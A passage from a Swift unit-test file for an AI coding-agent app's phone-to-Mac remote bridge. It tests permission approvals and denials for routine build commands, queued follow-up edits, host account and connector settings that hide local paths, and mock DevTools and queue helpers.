        let permission = PermissionRequest(id: "bash-1", title: "Bash", detail: nil, command: "swift test")
        await adapter.emit(.permissionRequested(permission), for: session.id, sequence: 1)
        await adapter.emit(.sessionStatusChanged(.waitingForApproval), for: session.id, sequence: 2)
        try await waitUntil { model.store.sessions.first?.status == .waitingForApproval }
        let awaited32 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "other", answer: .allowOnce))?.code
        XCTAssertEqual(awaited32,
                       .requestNotFound)
        let awaited33 = await bridge.perform(.answerApproval(taskID: taskID, requestID: "bash-1", answer: .allowOnce))
        XCTAssertNil(awaited33)
        let decisions = await adapter.permissionDecisions
        XCTAssertEqual(decisions["bash-1"], .allow)
        XCTAssertTrue(model.transcriptBySessionID[session.id]?.contains { $0.content == .permission(permission, state: .allowed) } == true)

        // A choice the card offers goes by its own route (§15.19).
        let second = PermissionRequest(id: "bash-2", title: "Bash", detail: nil, command: "rm -rf build")
        await adapter.emit(.permissionRequested(second), for: session.id, sequence: 4)
        try await waitUntil { bridge.conversation(of: taskID)?.turns.last?.items.contains { $0.requestId == "bash-2" } == true }
        let choices = try XCTUnwrap(bridge.conversation(of: taskID)?.turns.last?.items.last { $0.requestId == "bash-2" }?.choices)
        let deny = try XCTUnwrap(choices.first { $0.role == "destructive" })
        let wrong = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-2", choice: "9"))?.code
        XCTAssertEqual(wrong, .notAllowed)
        let chosen = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-2", choice: deny.id))
        XCTAssertNil(chosen)
        let denied = await adapter.permissionDecisions
        XCTAssertEqual(denied["bash-2"], .deny)

        // An answer that allows past this call takes the device's Terminal permission (§15.28).
        let third = PermissionRequest(id: "bash-3", title: "Bash", detail: nil, command: "swift build", actions: [
            PermissionRequestAction(id: "allow", label: "Allow", decision: .allow, kind: "allow_once"),
            PermissionRequestAction(id: "allow_session", label: "Allow for this session", decision: .allow, kind: "allow_session"),
            PermissionRequestAction(id: "deny", label: "Deny", decision: .deny, kind: "reject_once")])
        await adapter.emit(.permissionRequested(third), for: session.id, sequence: 6)
        try await waitUntil { bridge.conversation(of: taskID)?.turns.last?.items.contains { $0.requestId == "bash-3" } == true }
        let lasting = try XCTUnwrap(bridge.conversation(of: taskID)?.turns.last?.items.last { $0.requestId == "bash-3" }?
            .choices?.first { $0.title == "Allow for this session" })
        let withoutTerminal = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-3", choice: lasting.id))
        XCTAssertEqual(withoutTerminal?.reason, .terminal)
        let unanswered = await adapter.permissionDecisions
        XCTAssertNil(unanswered["bash-3"])
        let withTerminal = await bridge.perform(.chooseAnswer(taskID: taskID, requestID: "bash-3", choice: lasting.id,
                                                              mayElevate: true))
        XCTAssertNil(withTerminal)
        try await waitUntilAsync { await adapter.permissionDecisions["bash-3"] == .allow }

        // Editing a message on the Mac: the phone's text is not taken as the edit.
        model.composerDrafts.tasks.draft(for: session.id).editState = ConversationEditState(
            session: session, targetID: "t", previousID: nil, originalText: "x", draft: TaskDraftSnapshot(), entries: [])
        let awaited34 = await bridge.perform(.sendMessage(taskID: taskID, text: "Other"))
        XCTAssertEqual(awaited34?.code, .busy)
        XCTAssertEqual(awaited34?.reason, .editing, "Said as what it is about, for the device's own words")
        model.composerDrafts.tasks.draft(for: session.id).editState = nil

        // A message sent while a request waits declines it, as the composer's does, and goes the way the phone chose.
        let fourth = PermissionRequest(id: "bash-4", title: "Bash", detail: nil, command: "rm -rf DerivedData")
        await adapter.emit(.permissionRequested(fourth), for: session.id, sequence: 7)
        await adapter.emit(.sessionStatusChanged(.waitingForApproval), for: session.id, sequence: 8)
        try await waitUntil {
            model.store.sessions.first.map { model.pendingApprovals(in: $0).map(\.id) } == ["bash-4"]
        }
        let instead = await bridge.perform(.sendMessage(taskID: taskID, text: "Clean only the test products", followUp: .queue))
        XCTAssertNil(instead)
        try await waitUntilAsync { await adapter.permissionDecisions["bash-4"] == .deny }
        try await waitUntil { model.followUps.queue(for: session.id).last?.draft.text == "Clean only the test products" }

        await adapter.emit(.sessionStatusChanged(.running), for: session.id, sequence: 3)
        try await waitUntil { model.store.sessions.first?.status == .running }
        let awaited35 = await bridge.perform(.stopTurn(taskID: taskID))
        XCTAssertNil(awaited35)

        // The sidebar's Archive, which takes a running task too.
        await adapter.emit(.sessionStatusChanged(.running), for: session.id, sequence: 5)
        try await waitUntil { model.store.sessions.first?.status == .running }
        let archived = await bridge.perform(.archiveTask(taskID: taskID))
        XCTAssertNil(archived)
        XCTAssertFalse(model.store.sessions.contains { $0.id == session.id })
        await model.shutdown()
    }

    func testTheFirstRemoteComposerObservesASuggestionArrivingAfterItsRead() async throws {
        let preferences = UserDefaults.yardlet
        let previous = preferences.object(forKey: NextMessageSuggestionPreference.key)
        preferences.set(true, forKey: NextMessageSuggestionPreference.key)
        defer {
            if let previous { preferences.set(previous, forKey: NextMessageSuggestionPreference.key) }
            else { preferences.removeObject(forKey: NextMessageSuggestionPreference.key) }
        }
        let session = SessionRecord(harness: .claudeCode, workspaceURL: URL(filePath: "/tmp/composer-suggestion"),
            runtimeExecutableURL: URL(filePath: "/tmp/claude"), title: "Next message", status: .completed)
        let model = try Self.model(sessions: [session], transcripts: [:])
        XCTAssertNil(model.composerDrafts.tasks.existingDraft(for: session.id))
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        bridge.setWatchedTasks([session.id.uuidString])
        let first = try await bridge.composerState(taskID: session.id.uuidString).get()
        XCTAssertNil(first.nextMessageSuggestion)
        model.composerDrafts.tasks.draft(for: session.id).nextMessageSuggestion = "Run the parser tests"
        try await waitUntil {
            signals.changes.contains { change in
                if case let .composerState(id) = change { return id == session.id.uuidString }
                return false
            }
        }
        let updated = try await bridge.composerState(taskID: session.id.uuidString).get()
        XCTAssertEqual(updated.nextMessageSuggestion, "Run the parser tests")
        await model.shutdown()
    }

    func testComposerEditsKeepHostAttachmentsAndDraftAndRejectProviderHeldMessages() async throws {
        let session = SessionRecord(harness: .codex, workspaceURL: URL(filePath: "/tmp/composer-queue"),
            runtimeExecutableURL: URL(filePath: "/tmp/codex"), title: "Queue")
        let attachment = CodexUserInput.localImage(URL(filePath: "/tmp/composer-queue/image.png"))
        let queued = QueuedFollowUp(draft: CodexComposerDraft(inputs: [.text("Original"), attachment]))
        let held = QueuedFollowUp(draft: CodexComposerDraft(inputs: [.text("Provider held")]), state: .sent)
        let model = try Self.model(sessions: [session], transcripts: [:], queues: [session.id: [queued, held]])
        model.composerDrafts.tasks.draft(for: session.id).text = "Host draft"
        let bridge = AppModelRemoteBridge(model: model)
        let result = await bridge.composerAction(taskID: session.id.uuidString, action: "edit",
            itemID: "queued:\(queued.id.uuidString)", value: "Changed")
        _ = try result.get()
        XCTAssertEqual(model.followUps.item(queued.id, in: session.id)?.draft.inputs, [.text("Changed"), attachment])
        XCTAssertEqual(model.composerDrafts.tasks.draft(for: session.id).text, "Host draft")
        let refusal = await bridge.composerAction(taskID: session.id.uuidString, action: "edit",
            itemID: "queued:\(held.id.uuidString)", value: "Changed")
        guard case let .failure(error) = refusal else { return XCTFail("Provider-held messages cannot be overwritten") }
        XCTAssertEqual(error.code, .notAllowed)
        XCTAssertEqual(model.followUps.item(held.id, in: session.id)?.draft.text, "Provider held")
        await model.shutdown()
    }

    func testHostAccountsHarnessesAndConnectorsActOnTheHostAndKeepNoPaths() async throws {
        let root = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-accounts-\(UUID().uuidString)")
        let binDir = root.appending(path: "private-host-bin")
        try FileManager.default.createDirectory(at: binDir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: root) }
        let firstExec = binDir.appending(path: "claude")
        let secondExec = binDir.appending(path: "claude-beta")
        for url in [firstExec, secondExec] {
            try Data("#!/bin/sh\necho 2.1.80\n".utf8).write(to: url)
            try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: url.path(percentEncoded: false))
        }

        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeAccounts")))
        let runtimeSelections = RuntimeSelectionStore(
            defaults: defaults,
            candidates: { $0 == .claudeCode ? [firstExec, secondExec] : [] }
        )
        let connections = ProviderConnectionStore(fileURL: nil, snapshotCacheURL: nil, defaults: defaults)
        let work = try connections.add(name: "Work", harness: .claudeCode, home: root.appending(path: "private-account-home/work"))
        let backup = try connections.add(name: "Backup", harness: .claudeCode, home: root.appending(path: "private-account-home/backup"))
        let now = Date(timeIntervalSince1970: 1_792_158_000)
        connections.publishDefaults([
            HarnessAccountSnapshot(
                id: AccountSnapshotCache.defaultKey(for: .claudeCode),
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "default@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Default account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [AccountUsageMetric(id: "five_hour", label: "5h", usedFraction: 0.2, detail: "80% left", resetsAt: now.addingTimeInterval(3600), evidence: .exactQuota)],
                canLogin: true,
                canLogout: true
            )
        ])
        connections.publish(
            HarnessAccountSnapshot(
                id: work.id,
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "work@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Work account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [AccountUsageMetric(id: "five_hour", label: "5h", usedFraction: 0.4, detail: "60% left", resetsAt: now.addingTimeInterval(3600), evidence: .exactQuota)],
                canLogin: true,
                canLogout: true
            ),
            for: work
        )
        connections.publish(
            HarnessAccountSnapshot(
                id: backup.id,
                harness: .claudeCode,
                providerID: "anthropic",
                state: .signedIn,
                accountLabel: "backup@example.com",
                accountOrganization: "Acme",
                accountPlan: "Claude Max",
                detail: "Backup account",
                credentialOwner: "Claude Code credential store",
                checkedAt: now,
                usage: [],
                canLogin: true,
                canLogout: true
            ),
            for: backup
        )

        let githubID = UUID()
        let linearID = UUID()
        let connectorCenter = ConnectorCenter(environment: .init(
            repository: InMemoryConnectorRepository(records: [
                ConnectorRecord(
                    id: githubID, name: "GitHub", slug: "github",
                    serverURL: URL(string: "https://api.githubcopilot.com/mcp/")!,
                    authorization: .oauth, status: .connected,
                    tools: [.object(["name": .string("get_me")]), .object(["name": .string("list_issues")])],
                    toolsUpdatedAt: now, presetID: "github"
                ),
                ConnectorRecord(
                    id: linearID, name: "Linear", slug: "linear",
                    serverURL: URL(string: "https://mcp.linear.app/mcp")!,
                    authorization: .oauth, status: .notConnected, presetID: "linear"
                ),
                // A program on the host names its path; only a masked summary may travel.
                ConnectorRecord(
                    name: "Local server", slug: "local-server", serverURL: URL(string: "stdio://local-server")!,
                    status: .connected,
                    program: ConnectorProgram(runtime: .command, program: binDir.appending(path: "server").path(percentEncoded: false),
                                              origin: "Claude")
                )
            ]),
            credentials: InMemoryConnectorCredentialStore(),
            http: URLSessionConnectorTransport(),
            userAgent: nil,
            sha256: { $0 },
            clientVersion: "test"
        ))

        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: runtimeSelections,
            connections: connections,
            preferences: defaults,
            restoresIndexOnLaunch: false
        )
        model.connectorCenter = connectorCenter
        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }
        await bridge.setWatchingHostAccounts(true)
        XCTAssertTrue(bridge.snapshot().hostAccounts)

        let initial = try await bridge.hostAccounts(refreshHarnesses: []).get()
        let wire = RemoteJSON.string(initial)
        XCTAssertFalse(wire.contains("private-host-bin") || wire.contains("private-account-home") || wire.contains("homePath"))
        XCTAssertEqual(initial.accounts.filter { $0.harness == "claude-code" }.map(\.id), [AccountChoice.nativeID(for: .claudeCode), work.id, backup.id])
        XCTAssertEqual(initial.connectors.map(\.name), ["GitHub", "Linear", "Local server"])
        XCTAssertEqual(initial.connectors.first?.toolCount, 2)
        XCTAssertEqual(initial.connectors.first?.enabled, true)
        XCTAssertEqual(initial.connectorSetup, true)

        _ = try await bridge.setHostAccount(
            harness: "claude-code", accountID: work.id, automaticAssignment: true, settingID: nil, enabled: nil
        ).get()
        let workChoice = try XCTUnwrap(AppModelRemoteBridge.allHostAccountChoices(for: .claudeCode, in: connections).first { $0.id == work.id })
        XCTAssertTrue(connections.isInAutomaticAssignment(workChoice))
        XCTAssertTrue(connections.offersAutomaticNewTaskAccount(for: .claudeCode))

        let chosen = try await bridge.setHostAccount(
            harness: "claude-code", accountID: work.id, automaticAssignment: nil, settingID: nil, enabled: nil
        ).get()
        XCTAssertEqual(connections.selection[.claudeCode], work.id)
        XCTAssertFalse(connections.startsNewTasksAutomatically(for: .claudeCode))
        XCTAssertEqual(chosen.accounts.first { $0.id == work.id }?.current, true)

        let autoAccount = try await bridge.setHostAccount(
            harness: "claude-code", accountID: AppModelRemoteBridge.automaticAccountID, automaticAssignment: nil, settingID: nil, enabled: nil
        ).get()
        XCTAssertTrue(connections.startsNewTasksAutomatically(for: .claudeCode))
        XCTAssertTrue(autoAccount.picksNewTaskAccount)
        XCTAssertTrue(autoAccount.accounts.filter { $0.harness == "claude-code" }.allSatisfy { $0.current != true })

        let backupChoice = try XCTUnwrap(AppModelRemoteBridge.allHostAccountChoices(for: .claudeCode, in: connections).first { $0.id == backup.id })
        _ = try await bridge.setHostAccount(
            harness: "claude-code", accountID: backup.id, automaticAssignment: false, settingID: nil, enabled: nil
        ).get()
        XCTAssertFalse(connections.isInAutomaticAssignment(backupChoice))

        let updatedSetting = try await bridge.setHostAccount(
            harness: nil, accountID: nil, automaticAssignment: nil, settingID: YardletSetting.continueAtUsageLimit.id, enabled: false
        ).get()
        XCTAssertFalse(UsageLimitAutoContinuePreference.isOn(in: defaults))
        XCTAssertFalse(updatedSetting.continuesAtUsageLimit)

        let disallowedSetting = await bridge.setHostAccount(
            harness: nil, accountID: nil, automaticAssignment: nil, settingID: "unrelated_setting", enabled: true
        )
        guard case let .failure(settingError) = disallowedSetting else { return XCTFail("Unlisted setting accepted") }
        XCTAssertEqual(settingError.code, RemoteErrorCode.notAllowed)

        _ = try await bridge.setHostHarnessRuntime(harness: "claude-code", choiceID: "install:1").get()
        XCTAssertEqual(runtimeSelections.selectedURL(for: .claudeCode), secondExec.standardizedFileURL)
        XCTAssertTrue(runtimeSelections.isChosen(.claudeCode))

        _ = try await bridge.setHostHarnessRuntime(harness: "claude-code", choiceID: AppModelRemoteBridge.automaticRuntimeChoiceID).get()
        XCTAssertFalse(runtimeSelections.isChosen(.claudeCode))

        let connectorOff = try await bridge.setHostConnector(id: githubID.uuidString, enabled: false).get()
        XCTAssertFalse(connectorCenter.isOn(githubID))
        XCTAssertEqual(connectorOff.connectors.first { $0.id == githubID.uuidString }?.enabled, false)

        let disconnectedToggle = await bridge.setHostConnector(id: linearID.uuidString, enabled: false)
        guard case let .failure(connectorError) = disconnectedToggle else { return XCTFail("Disconnected connector toggled") }
        XCTAssertEqual(connectorError.code, RemoteErrorCode.notAllowed)

        let claudeAIOff = try await bridge.setHostConnector(id: YardletSetting.claudeAIConnectors.id, enabled: false).get()
        XCTAssertFalse(ClaudeAIConnectorPreference.isEnabled(in: defaults))
        XCTAssertFalse(claudeAIOff.claudeAIConnectors)

        await bridge.setWatchingHostAccounts(false)
        await model.shutdown()
    }

    // MARK: - Helpers

    private static func model(sessions: [SessionRecord], transcripts: [UUID: [TranscriptEntry]],
                              queues: [UUID: [QueuedFollowUp]] = [:], schedules: [ScheduledTask] = [],
                              archived: [SessionRecord] = [], modelCatalogs: HarnessModelCatalogStore? = nil) throws -> AppModel {
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeTests")))
        let repository = InMemorySessionRepository(sessions: sessions + archived, archived: archived.map(\.id))
        return AppModel(
            store: SessionStore(sessions: sessions, repository: repository),
            runtimeSelections: RuntimeSelectionStore(defaults: defaults),
            modelCatalogs: modelCatalogs,
            initialTranscripts: transcripts,
            initialCodexQueues: queues,
            codexQueueRepository: InMemoryRemoteQueueRepository(),
            scheduleRepository: InMemoryScheduledTaskRepository(snapshot: ScheduleSnapshot(schedules: schedules)),
            restoresIndexOnLaunch: false)
    }


    private func waitUntilAsync(timeout: Duration = testWaitLimit, _ condition: () async -> Bool,
                                file: StaticString = #filePath, line: UInt = #line) async throws {
        let deadline = ContinuousClock.now + timeout
        while await !condition() {
            guard ContinuousClock.now < deadline else { return XCTFail("Condition not met in time", file: file, line: line) }
            try await Task.sleep(for: .milliseconds(10))
        }
    }

    // MARK: - Sleep

    func testAPairedPhoneKeepsTheMacAwakeWhileATaskWaitsOnAnApproval() {
        let folder = URL(filePath: "/tmp/remote-bridge-fixture", directoryHint: .isDirectory)
        let waiting = SessionRecord(harness: .claudeCode, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/claude"),
                                    title: "Approve", status: .waitingForApproval)
        let idle = SessionRecord(harness: .codex, workspaceURL: folder, runtimeExecutableURL: URL(filePath: "/tmp/codex"),
                                 title: "Idle", status: .ready)
        XCTAssertFalse(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: false, sessions: [waiting]),
                       "Without a phone, waiting is not working, as in the Codex app")
        XCTAssertTrue(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: true, sessions: [waiting, idle]))
        XCTAssertFalse(AppModel.keepsMacAwake(hasRunningWork: false, phoneCanAnswer: true, sessions: [idle]))
        XCTAssertTrue(AppModel.keepsMacAwake(hasRunningWork: true, phoneCanAnswer: false, sessions: [idle]))
    }

    // MARK: - Host Settings (§15.36)

    func testHostSettingsBridgeValidatesMutationsAndSignalsChanges() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-settings-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: folder) }
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)

        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeSettings")))
        let runtimes = RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false)
        let model = AppModel(
            store: SessionStore(repository: InMemorySessionRepository()),
            runtimeSelections: runtimes,
            preferences: defaults,
            restoresIndexOnLaunch: false)
        let instructions = YardletInstructionsStore(directory: folder.appending(path: "instructions"), defaults: defaults)
        instructions.text = "Prefer small diffs."
        model.yardletInstructions = instructions
        model.routingEvaluation = RoutingEvaluationStore(directory: folder.appending(path: "evaluation"), defaults: defaults)
        model.lidSleepHelper = LidSleepHelper(backend: FakeLidSleepHelperBackend(status: .needsApproval))
        model.tokenUsage = TokenUsageCenter(
            directory: folder.appending(path: "usage"),
            summary: TokenUsageSummary(days: [], groups: [:], updatedAt: Date()))

        let bridge = AppModelRemoteBridge(model: model)
        let signals = SignalRecorder()
        bridge.setChangeHandler { signals.record($0) }

        let initial = try await bridge.hostSettings().get()
        XCTAssertNotNil(initial.values["follow_up_behavior"])
        XCTAssertNotNil(initial.values["memory_saver"])
        XCTAssertNil(initial.values["language"], "Client-local language is excluded from host Settings")
        XCTAssertNil(initial.values["check_for_updates"], "Client-local update check is excluded from host Settings")
        XCTAssertEqual(initial.instructions?.text, "Prefer small diffs.")
        XCTAssertEqual(initial.instructions?.hasEvaluation, true)
        XCTAssertEqual(initial.lidHelperStatus, "needsApproval")

        // A client-local setting cannot be changed through setHostSetting.
        let localRefusal = await bridge.setHostSetting(setting: "language", value: "ko", confirmed: true)
        guard case let .failure(localError) = localRefusal else { return XCTFail("Expected client-local setting refusal") }
        XCTAssertEqual(localError.code, .notAllowed)

        // Settings with asksEveryTime require confirmed: true.
        let unconfirmed = await bridge.setHostSetting(setting: "agent_browser_tools", value: "off", confirmed: false)
        guard case let .failure(unconfirmedError) = unconfirmed else { return XCTFail("Expected unconfirmed refusal") }
        XCTAssertEqual(unconfirmedError.code, .notAllowed)
        let confirmed = try await bridge.setHostSetting(setting: "agent_browser_tools", value: "off", confirmed: true).get()
        XCTAssertEqual(confirmed.values["agent_browser_tools"], "off")

        // Turning off lid-closed sleep when the helper is not ready on the host is refused.
        let lidRefusal = await bridge.setHostSetting(setting: "keep_working_with_lid_closed", value: "on", confirmed: true)
        guard case let .failure(lidError) = lidRefusal else { return XCTFail("Expected lid helper refusal") }
        XCTAssertEqual(lidError.code, .notAllowed)

        // When the helper is ready on the host, the lid-closed setting can be turned on and off.
        model.lidSleepHelper = LidSleepHelper(backend: FakeLidSleepHelperBackend(status: .ready))
        let lidAllowed = try await bridge.setHostSetting(setting: "keep_working_with_lid_closed", value: "on", confirmed: true).get()
        XCTAssertEqual(lidAllowed.values["keep_working_with_lid_closed"], "on")

        // Ordinary host settings apply immediately and emit .hostSettings while watched.
        await bridge.setWatchesHostSettings(true)
        let followUp = try await bridge.setHostSetting(setting: "follow_up_behavior", value: "queue", confirmed: false).get()
        XCTAssertEqual(followUp.values["follow_up_behavior"], "queue")
        XCTAssertEqual(defaults.string(forKey: FollowUpMode.preferenceKey), "queue")
        try await waitUntilAsync { signals.changes.contains(.hostSettings) }

        // Instructions save updates the store and rejects oversized payloads.
        let savedInstructions = try await bridge.saveHostInstructions(text: "Run focused tests first.").get()
        XCTAssertEqual(savedInstructions.instructions?.text, "Run focused tests first.")
        XCTAssertEqual(instructions.text, "Run focused tests first.")
        let oversized = await bridge.saveHostInstructions(text: String(repeating: "x", count: 70_000))
        guard case let .failure(oversizedError) = oversized else { return XCTFail("Expected oversized refusal") }
        XCTAssertEqual(oversizedError.code, .tooLarge)

        await bridge.setWatchesHostSettings(false)
        await model.shutdown()
    }

    /// The page is built for any change of a setting or the vault, and the rows read every counted session.
    func testHostUsageRowsAreReadAgainOnlyWhenWhatTheyShowChanges() async throws {
        let folder = FileManager.default.temporaryDirectory.appending(path: "remote-bridge-usage-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: folder) }
        let workspace = folder.appending(path: "app", directoryHint: .isDirectory).standardizedFileURL
        let session = SessionRecord(harness: .claudeCode, workspaceURL: workspace, runtimeExecutableURL: URL(filePath: "/usr/bin/true"),
                                    title: "First title", providerSessionID: "provider")
        let store = SessionStore(repository: InMemorySessionRepository(sessions: [session]))
        try await store.restore()
        let defaults = try XCTUnwrap(UserDefaults(suiteName: testDefaultsSuite("RemoteBridgeUsageRows")))
        let runtimes = RuntimeSelectionStore(defaults: defaults, discoversRuntimes: false, loadsPersistedSelections: false)
        let model = AppModel(store: store, runtimeSelections: runtimes, preferences: defaults, restoresIndexOnLaunch: false)

        func counts(requests: Int) -> TokenUsageSummary {
            var amount = TokenUsageAmount()
            amount.requests = requests
            let tasks: [TokenUsageSummary.Key: TokenUsageAmount] = [
                TokenUsageSummary.Key(harness: .claudeCode, value: "provider", folder: workspace.path): amount,
                // Sessions Yardlet did not start, under the task's folder and in no project's.
                TokenUsageSummary.Key(harness: .claudeCode, value: "nested", folder: workspace.appending(path: "packages/web").path): amount,
                TokenUsageSummary.Key(harness: .claudeCode, value: "outside", folder: folder.appending(path: "tools").standardizedFileURL.path): amount
            ]
            return TokenUsageSummary(days: [], groups: [.month: [.task: tasks]], updatedAt: Date())
        }
        model.tokenUsage = TokenUsageCenter(directory: folder.appending(path: "usage"), summary: counts(requests: 1))
        let bridge = AppModelRemoteBridge(model: model)
        func rows(_ grouping: TokenUsageGrouping) -> [RemoteHostSettings.Usage.Row] {
            bridge.buildHostSettings(in: model).usage?.rows[TokenUsageRange.month.rawValue]?[grouping.rawValue] ?? []
        }

        XCTAssertEqual(Set(rows(.task).map(\.title)), ["First title", "web", "tools"])
        XCTAssertEqual(Set(rows(.project).map(\.title)), ["app", "tools"], "A folder counts with the nearest project above it")
        try await store.updateSession(id: session.id, status: .running)
        _ = rows(.task)
        XCTAssertEqual(bridge.hostUsageRowBuilds, 1, "Nothing the rows show changed")

        try await store.renameSession(id: session.id, title: "Second title")
        XCTAssertEqual(Set(rows(.task).map(\.title)), ["Second title", "web", "tools"])
        XCTAssertEqual(bridge.hostUsageRowBuilds, 2)

        let project = try XCTUnwrap(model.projects.project(containingRoot: workspace))
        model.projects.rename(project.id, to: "Renamed")
        XCTAssertEqual(rows(.project).first { $0.id == project.id.uuidString }?.title, "Renamed")
        XCTAssertEqual(bridge.hostUsageRowBuilds, 3)

        model.tokenUsage.receive(counts(requests: 5))
        XCTAssertEqual(rows(.project).first { $0.id == project.id.uuidString }?.amount.requests, 10)
        XCTAssertEqual(bridge.hostUsageRowBuilds, 4)
        await model.shutdown()
    }
}

/// A browser host whose tabs answer DevTools as an idle page does: the layout `layout` names, a picture, and an empty
/// result for anything else.
@MainActor
final class AnsweringHostConnection: BrowserHostConnection {
    var eventHandler: ((BrowserHostEvent) -> Void)?
    private(set) var sent: [BrowserHostCommand] = []
    private(set) var calls: [(method: String, params: JSONValue)] = []
    var layout = (width: 1280.0, height: 800.0, pageY: 0.0, ratio: 2.0)
    /// Off: the page does not say which document it shows, as when it is between documents.
    var answersFrameTree = true
    /// The page's frames when set (`Page.getFrameTree`'s result), else one main frame.
    var frameTree: String?
    /// What the focused field is, as the vault's world reads it: `password`, `other` or `unknown`.
    var focusedField = "other"
    /// Called with each DevTools method as it arrives, before it is answered.
    var onCall: ((String) -> Void)?
    /// Methods answered with an error, as Chromium answers a call it cannot take.
    var refuses: Set<String> = []
    /// What the page's copy of its selection gives (`RemoteTabCopies.copyFunction`): nil copies nothing.
    var copiedText: String?
    /// Custom screenshot payload returned by `Page.captureScreenshot`, defaulting to `"JPEG"`.
    var screenshotData: Data?

    func send(_ command: BrowserHostCommand) {
        sent.append(command)
        guard case .devTools(let tab, let message) = command,
              let object = try? JSONDecoder().decode(JSONValue.self, from: Data(message.utf8)),
              let id = object["id"]?.integerValue, let method = object["method"]?.stringValue else { return }
        calls.append((method, object["params"] ?? .object([:])))
        onCall?(method)
        let result: String = switch method {
        case "Page.getLayoutMetrics":
            #"{"cssVisualViewport":{"clientWidth":\#(layout.width),"clientHeight":\#(layout.height),"pageX":0,"pageY":\#(layout.pageY)}}"#
        case "Runtime.evaluate" where object["params"]?["expression"]?.stringValue?.contains("activeElement") == true:
            #"{"result":{"type":"string","value":"\#(focusedField)"}}"#
        case "Page.createIsolatedWorld": #"{"executionContextId":7}"#
        case "Page.getFrameTree" where answersFrameTree && frameTree != nil: frameTree ?? ""
        case "Runtime.evaluate" where object["params"]?["expression"]?.stringValue?.contains("navigator.userAgent") == true:
            #"{"result":{"type":"object","value":["Mozilla/5.0 (Macintosh) Chrome/154.0.0.0 Safari/537.36",[]]}}"#
        case "Runtime.evaluate": #"{"result":{"type":"number","value":\#(layout.ratio)}}"#
        case "Page.captureScreenshot": #"{"data":"\#((screenshotData ?? Data("JPEG".utf8)).base64EncodedString())"}"#
        case "Runtime.callFunctionOn" where object["params"]?["functionDeclaration"]?.stringValue?.contains("ClipboardEvent") == true:
            #"{"result":{"type":"object","value":\#(copiedText.map { RemoteJSON.string(["text": $0]) } ?? "null")}}"#
        case "Page.addScriptToEvaluateOnNewDocument": #"{"identifier":"9"}"#
        case "Page.getFrameTree" where answersFrameTree:
            #"{"frameTree":{"frame":{"id":"main","loaderId":"L1","url":"https://github.com/login"}}}"#
        case "Page.getFrameTree": #"{"frameTree":{"frame":{}}}"#
        default: "{}"
        }
        let answer = refuses.contains(method) ? #"{"id":\#(id),"error":{"code":-32000,"message":"refused"}}"#
            : #"{"id":\#(id),"result":\#(result)}"#
        DispatchQueue.main.async { [weak self] in
            MainActor.assumeIsolated { self?.eventHandler?(.devTools(tab: tab, message: answer)) }
        }
    }

    func terminate() {}

    func visibility(of tab: BrowserTab) -> [Bool] {
        sent.compactMap { if case .visibility(let id, let hidden) = $0, id == tab.id { hidden } else { nil } }
    }
}

/// The Mac's other apps as the browser asks for them: every address has an app, and what was opened is kept.
@MainActor
final class RecordingExternalApps: BrowserExternalApps {
    private(set) var opened: [URL] = []
    func appName(for url: URL) -> String? { "Mail" }
    func open(_ url: URL) { opened.append(url) }
}

final class SignalRecorder: @unchecked Sendable {
    private let lock = NSLock()
    private var recorded: [RemoteBridgeChange] = []
    func record(_ change: RemoteBridgeChange) { lock.withLock { recorded.append(change) } }
    var changes: [RemoteBridgeChange] { lock.withLock { recorded } }
}

private extension RemoteEvent {
    static func items(_ items: [RemoteItem]) -> RemoteEvent {
        var event = RemoteEvent(.conversationReset)
        event.items = items
        return event
    }
}

/// A follow-up queue kept in memory only.
final class InMemoryRemoteQueueRepository: CodexQueueRepository {
    private var queues: [UUID: [QueuedFollowUp]] = [:]
    private var paused = Set<UUID>()
    private var shell: [UUID: [ClaudeShellDelivery]] = [:]

    func load(for sessionID: UUID) -> [QueuedFollowUp] { queues[sessionID] ?? [] }
    func save(_ queue: [QueuedFollowUp], for sessionID: UUID) { queues[sessionID] = queue }
    func remove(for sessionID: UUID) {
        queues[sessionID] = nil
        paused.remove(sessionID)
    }
    func isPaused(for sessionID: UUID) -> Bool { paused.contains(sessionID) }
    func setPaused(_ isPaused: Bool, for sessionID: UUID) {
        if isPaused { paused.insert(sessionID) } else { paused.remove(sessionID) }
    }
    func loadShellDeliveries(for sessionID: UUID) -> [ClaudeShellDelivery] { shell[sessionID] ?? [] }
    func saveShellDeliveries(_ deliveries: [ClaudeShellDelivery], for sessionID: UUID) { shell[sessionID] = deliveries }
}

private actor PausedTerminalSink {
    private(set) var bytes = Data()
    private(set) var isPaused = false
    private(set) var hasExited = false
    private(set) var exitCode: Int32?
    private var continuation: CheckedContinuation<Void, Never>?
    private var released = false
    func accept(_ update: RemoteTerminalUpdate) async {
        switch update {
        case let .output(data):
            bytes.append(data)
